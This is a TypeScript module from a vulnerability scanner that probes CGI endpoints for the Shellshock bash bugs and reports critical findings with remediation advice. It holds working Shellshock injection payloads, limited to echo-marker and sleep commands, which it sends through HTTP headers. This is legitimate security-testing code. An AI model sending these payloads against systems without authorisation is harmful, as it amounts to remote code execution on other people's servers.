import type { FindingInput } from "../types";
import { pace, withNet, type NetContext } from "./net-options";

/**
 * Active Shellshock (CVE-2014-6271 and related bash CVEs) probe.
 *
 * Shellshock lets a crafted environment variable value that starts with a bash
 * function definition (`() { :;};`) smuggle trailing commands that vulnerable
 * bash executes. Over HTTP this is reachable through CGI: request headers
 * (User-Agent, Referer, Cookie, ...) become environment variables passed to the
 * CGI process, so a vulnerable `/cgi-bin/*` (or .cgi/.sh/.pl) endpoint runs our
 * command.
 *
 * Detection is non-destructive by design: we only ever inject `echo <marker>`
 * (confirmed by the marker reflecting in the response) and `sleep <n>`
 * (confirmed by a reliable time delay). No filesystem/system data is read or
 * stored — those two techniques already prove code execution with certainty.
 */

const REQUEST_TIMEOUT_MS = 12_000;
const MAX_ATTEMPTS = 60;
const SLEEP_SECONDS = 6;
const SLEEP_THRESHOLD_MS = SLEEP_SECONDS * 1000 - 1200; // allow for jitter

/** Header names that CGI maps into environment variables. */
const HEADER_VECTORS = ["User-Agent", "Referer", "Cookie", "X-PARASIITE"] as const;

type Technique = "echo" | "sleep";

function buildEchoPayloads(marker: string): string[] {
  return [
    // CVE-2014-6271 (classic)
    `() { :;}; echo; echo ${marker}`,
    // Content-injection variant (marker rendered into the response body)
    `() { :;}; echo Content-Type: text/plain; echo; echo ${marker}`,
    // CVE-2014-6278
    `() { _; } >_[$($())] { echo; echo ${marker}; }`,
    // CVE-2014-7169 style function-def prefix
    `() { :;}; /bin/echo ${marker}`,
  ];
}

function buildSleepPayloads(): string[] {
  return [
    `() { :;}; /bin/sleep ${SLEEP_SECONDS}`,
    `() { :;}; /bin/bash -c "sleep ${SLEEP_SECONDS}"`,
    `() { _; } >_[$($())] { /bin/sleep ${SLEEP_SECONDS}; }`,
  ];
}

export interface ShellshockHit {
  url: string;
  header: string;
  technique: Technique;
  proof: string;
}

export interface ShellshockResult {
  tested: boolean;
  vulnerable: boolean;
  attempts: number;
  candidateCount: number;
  hits: ShellshockHit[];
  note: string;
}

async function timedFetch(
  url: string,
  headerName: string,
  payload: string,
  ctx?: NetContext
): Promise<{ status: number; body: string; ms: number } | null> {
  const controller = new AbortController();
  const timeout = setTimeout(() => controller.abort(), REQUEST_TIMEOUT_MS);
  const t0 = Date.now();
  try {
    await pace(ctx);
    const res = await fetch(
      url,
      withNet(ctx, {
        method: "GET",
        redirect: "manual",
        signal: controller.signal,
        headers: { [headerName]: payload, Accept: "*/*" },
      })
    );
    const body = (await res.text().catch(() => "")).slice(0, 20_000);
    return { status: res.status, body, ms: Date.now() - t0 };
  } catch {
    return null;
  } finally {
    clearTimeout(timeout);
  }
}

/**
 * Probe a set of CGI candidate URLs for Shellshock. Callers must pass URLs that
 * have already been SSRF-validated (both scanners resolve/guard first).
 */
export async function checkShellshock(
  candidates: string[],
  opts: { ctx?: NetContext; maxAttempts?: number } = {}
): Promise<ShellshockResult> {
  const ctx = opts.ctx;
  const budget = Math.min(opts.maxAttempts ?? MAX_ATTEMPTS, MAX_ATTEMPTS);
  const unique = Array.from(new Set(candidates)).slice(0, 20);

  const result: ShellshockResult = {
    tested: false,
    vulnerable: false,
    attempts: 0,
    candidateCount: unique.length,
    hits: [],
    note: "",
  };

  if (unique.length === 0) {
    result.note = "No CGI-like endpoints discovered to probe.";
    return result;
  }

  for (const url of unique) {
    if (result.attempts >= budget) break;

    // Baseline timing for the blind sleep comparison (no payload).
    const baseline = await timedFetch(url, "User-Agent", "PARASIITE-Scanner/1.0", ctx);
    result.attempts++;
    result.tested = true;
    // If the endpoint is clearly absent, skip deep probing to save budget.
    if (baseline && baseline.status === 404) continue;

    let endpointHit = false;

    // Echo-marker technique across header vectors.
    for (const header of HEADER_VECTORS) {
      if (result.attempts >= budget || endpointHit) break;
      const marker = `SSHK${Math.random().toString(36).slice(2, 10).toUpperCase()}`;
      for (const payload of buildEchoPayloads(marker)) {
        if (result.attempts >= budget) break;
        const res = await timedFetch(url, header, payload, ctx);
        result.attempts++;
        if (res && res.body.includes(marker)) {
          result.hits.push({
            url,
            header,
            technique: "echo",
            proof: `Injected echo marker ${marker} via ${header} was reflected in the response body (HTTP ${res.status}).`,
          });
          result.vulnerable = true;
          endpointHit = true;
          break;
        }
      }
    }

    // Blind time-based technique (only if echo did not already confirm).
    for (const header of HEADER_VECTORS) {
      if (result.attempts >= budget || endpointHit) break;
      for (const payload of buildSleepPayloads()) {
        if (result.attempts >= budget) break;
        const res = await timedFetch(url, header, payload, ctx);
        result.attempts++;
        const baseMs = baseline?.ms ?? 0;
        if (res && res.ms >= SLEEP_THRESHOLD_MS && res.ms - baseMs >= SLEEP_THRESHOLD_MS - 500) {
          // Confirm with a second sleep to rule out a one-off slow response.
          const confirm = await timedFetch(url, header, payload, ctx);
          result.attempts++;
          if (confirm && confirm.ms >= SLEEP_THRESHOLD_MS) {
            result.hits.push({
              url,
              header,
              technique: "sleep",
              proof: `Blind time-based: sleep ${SLEEP_SECONDS}s via ${header} delayed the response to ${res.ms}ms (baseline ${baseMs}ms), confirmed at ${confirm.ms}ms.`,
            });
            result.vulnerable = true;
            endpointHit = true;
            break;
          }
        }
      }
    }
  }

  result.note = result.vulnerable
    ? `VULNERABLE: Shellshock command execution confirmed on ${result.hits.length} endpoint/header vector(s).`
    : `Not vulnerable — no command execution detected across ${unique.length} CGI candidate(s) in ${result.attempts} request(s).`;
  return result;
}

/** Multi-line evidence summary for the scan evidence blob. */
export function shellshockEvidenceLine(r: ShellshockResult): string {
  if (r.candidateCount === 0) return `  ${r.note}`;
  const head = `  ${r.vulnerable ? "VULNERABLE" : "not vulnerable"} — ${r.candidateCount} candidate(s), ${r.attempts} request(s). ${r.note}`;
  if (!r.hits.length) return head;
  const lines = r.hits.map((h) => `    - [${h.technique}] ${h.url} via ${h.header}: ${h.proof}`);
  return `${head}\n${lines.join("\n")}`;
}

/** Deterministic CRITICAL finding per confirmed Shellshock hit. */
export function shellshockFinding(hit: ShellshockHit): FindingInput {
  return {
    title: "Shellshock — bash remote code execution (CVE-2014-6271)",
    severity: "CRITICAL",
    category: "Shellshock / RCE",
    description:
      `The CGI endpoint ${hit.url} is vulnerable to Shellshock (CVE-2014-6271 / bash function-definition ` +
      `environment-variable injection). A crafted ${hit.header} header caused the server to execute an ` +
      `attacker-supplied command (${hit.technique === "sleep" ? "confirmed via a blind time delay" : "confirmed by reflecting an injected marker"}). ` +
      `This is unauthenticated remote code execution and allows full server compromise.`,
    evidence: hit.proof,
    remediation:
      "1) Update bash to a patched build (>= 4.3 with the CVE-2014-6271/6277/6278/7169/7186/7187 fixes) and restart the web server / CGI services. " +
      "2) Remove or disable unused CGI scripts and mod_cgi/mod_cgid where not required. " +
      "3) Add a WAF rule to block '() {' in request headers as interim mitigation. " +
      "4) Investigate for prior exploitation (unexpected processes, cron, outbound connections) and rotate exposed secrets. " +
      "5) Re-scan to confirm remediation.",
    references: [
      "https://nvd.nist.gov/vuln/detail/CVE-2014-6271",
      "https://nvd.nist.gov/vuln/detail/CVE-2014-7169",
      "https://nvd.nist.gov/vuln/detail/CVE-2014-6278",
      "https://cwe.mitre.org/data/definitions/78.html",
    ],
  };
}
